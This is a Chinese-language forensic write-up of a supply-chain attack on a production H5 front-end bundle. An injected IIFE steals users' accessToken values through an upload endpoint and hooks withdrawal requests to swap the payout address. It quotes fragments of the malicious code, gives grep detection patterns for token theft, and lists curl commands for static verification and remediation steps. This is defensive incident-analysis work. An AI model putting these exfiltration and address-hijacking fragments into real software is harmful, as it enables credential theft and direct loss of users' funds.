# 生产前端包恶意 IIFE 取证与复现（供应链投毒 / 提现地址劫持）

## 原理

目标 H5 的生产主包 `app.<hash>.js` 由第三方 CDN 下发，包头部被插入一段与业务无关的 IIFE（独立闭包，结尾常带投放标记注释），实现两件事：

1. **token 外带**：读 `localStorage.accessToken`，用 `FormData` 以 `credentials:'omit'` 方式 `POST /upload/file`：
   - `_fd.append('path','stolen/<name>_tok.txt')`
   - `_fd.append('file', new Blob([JSON.stringify({t:token, u:location.href, ua:navigator.userAgent, ts:Date.now(), ref:document.referrer})]))`
2. **提现改道**：Hook `XMLHttpRequest.prototype.open/send` 与 `window.fetch`；当请求 URL 含 `/app-api/apps/pay/withdraw` 时，动态加载控制配置 `https://<CDN>/stolen/<name>_config.js`，执行 `p.set('transferTo', cfg.our)`，并把 `{orig, new}` 请求体再次外带到 `/upload/file`。

控制配置是纯静态 JS，带 `enabled` 开关：`enabled=true` 时真实用户提现的收款地址会被静默替换为攻击者地址；`amount`/`mode` 控制改单金额与模式。属**全站 accessToken 批量泄露 + 直接资金劫持**。

## 前置条件

- 主页面 `/`（或对应 H5 入口）公开可访问，无需登录/凭据。
- 能直连站点与 CDN。**本地有 mitmproxy/企业代理时必须加 `--noproxy '*'` 或换独立出口**，否则可能拉到代理页/旧缓存，导致假阴性。
- 只做静态取证；不要读取 `stolen/*_tok*.txt`（会触碰真实用户凭据），也不要用真实 token 去“验证上报成功”。

## 复现步骤（4 个请求）

### 1) 确认生产页面实际引用的 bundle

```bash
curl -sk --noproxy '*' https://<TARGET>/ \
  | grep -oE '<script[^>]+src="[^"]+"'
```

判据：主包 `src` 指向**非本站域名**的 CDN（如 `https://<CDN>/www/<buildid>/app.<hash>.js`）。
注意：以 HTML 里当前引用的 `<hash>` 为准，不要用历史抓到的旧 hash——该类站点前端包会多次改动。

### 2) 拉取 bundle 并检查头部 IIFE

```bash
curl -sk --noproxy '*' -o app.js 'https://<CDN>/www/<buildid>/app.<hash>.js'
ls -l app.js
head -c 8192 app.js
grep -nE "localStorage\.getItem\('accessToken'\)|/upload/file|path=.*stolen|prototype\.open|transferTo|__NANA|NANA_WATCH" app.js
```

判据（需同时命中）：
- 文件**开头**就是一段独立 IIFE，与后面的业务代码风格明显不同；
- 含 `localStorage.getItem('accessToken')` 或等价读 token 语句；
- 含 `/upload/file` + `path=...stolen...`（外带落点与文件名）；
- 含 `XMLHttpRequest.prototype.open/send` / `window.fetch` Hook，以及
  `indexOf('/app-api/apps/pay/withdraw') >= 0` 后 `set('transferTo', cfg.our)`；
- 结尾带投放标记注释（本例 `//NANA_WATCH_20261106`），说明是人工投放而非构建残留。

### 3) 拉控制配置，判定是否实际生效

```bash
curl -sk --noproxy '*' 'https://<CDN>/stolen/<name>_config.js'
```

回显形如：

```js
window.__<NAME>_CFG__={"enabled":true,"our":"0x<REDACTED>","amount":1,"mode":"user","ts":1794209060};
```

判据：
- `enabled=true` → 提现改写**实际生效**，按 critical（资金劫持）定性；
- `enabled=false` → 仅预置/备用开关，仍按 token 批量外泄记 high，并持续监控开关变化；
- `our` 为收款地址（入库/报告时脱敏），`amount`/`mode` 说明改单策略。

### 4) 确认同源外带端点存在（不提交数据）

```bash
curl -sk -o /dev/null -w '%{http_code}\n' https://<TARGET>/upload/file
```

回显示例：`500 {"code":-1,"error":"The system is busy, please try again later.","message":"Request method 'GET' not supported"}`

判据：`405/500` 且 body 明确“GET not supported” → 端点存在且只接受 POST（与脚本中的 `POST /upload/file` 吻合）。
**到此为止，不要真的 POST 任何 token/凭据。**

## 判据汇总 / 定级

| 条件 | 含义 |
|---|---|
| 页面引用第三方 CDN 上的 `app.<hash>.js` | 篡改面在资源域，不在本站构建 |
| 包头部含独立 IIFE + token 读取 + `/upload/file` + `path=stolen/*` | token 批量外带成立 |
| Hook 提现接口并 `set('transferTo', cfg.our)` | 提现收款地址可被静默改道 |
| 控制配置 `enabled=true` | 改写实际生效 → **critical** |
| 控制配置 `enabled=false` | 预置未启用 → high（token 外带仍成立） |

## 常见失败 / 假阴性原因

1. **走本地代理**：CDN 返回代理错误页/不同内容/403，误判“包里没有”。必须 `--noproxy '*'` 或用独立出口复验。
2. **只看首页 HTML**：不下载 CDN 上的实际 bundle，看不到注入代码。
3. **用旧 hash**：该类前端包会被多次改动（历史记录里旧版曾把 accessToken 拼到另一第三方域名），必须按当前 HTML 引用的 hash 拉取。
4. **只搜业务关键字**：注入 IIFE 在文件最前部，`head -c 8K` 就能看到；大文件整体 grep 时注意排除 sourcemap/压缩后混淆，优先搜 `upload/file`、`stolen`、`transferTo`、`localStorage.accessToken`。
5. **误把预置当已利用**：`enabled=false` 时不要写成“资金已被劫持”，只能写“具备劫持能力/开关未启用”。

## 处置建议

- 立即从入口 HTML 移除该 `<script>` 引用，回滚到可信构建产物并核对哈希；
- 排查 CDN/对象存储写权限与发布链路（谁能在 `/www/<buildid>/` 写入）；
- 全站轮换 accessToken / 强制重登，审计提现流水与 `transferTo` 异常变更；
- 保留 `app.js` 原文与控制配置作为取证，封存 `stolen/*_tok*.txt` 仅作证据，不作明文扩散。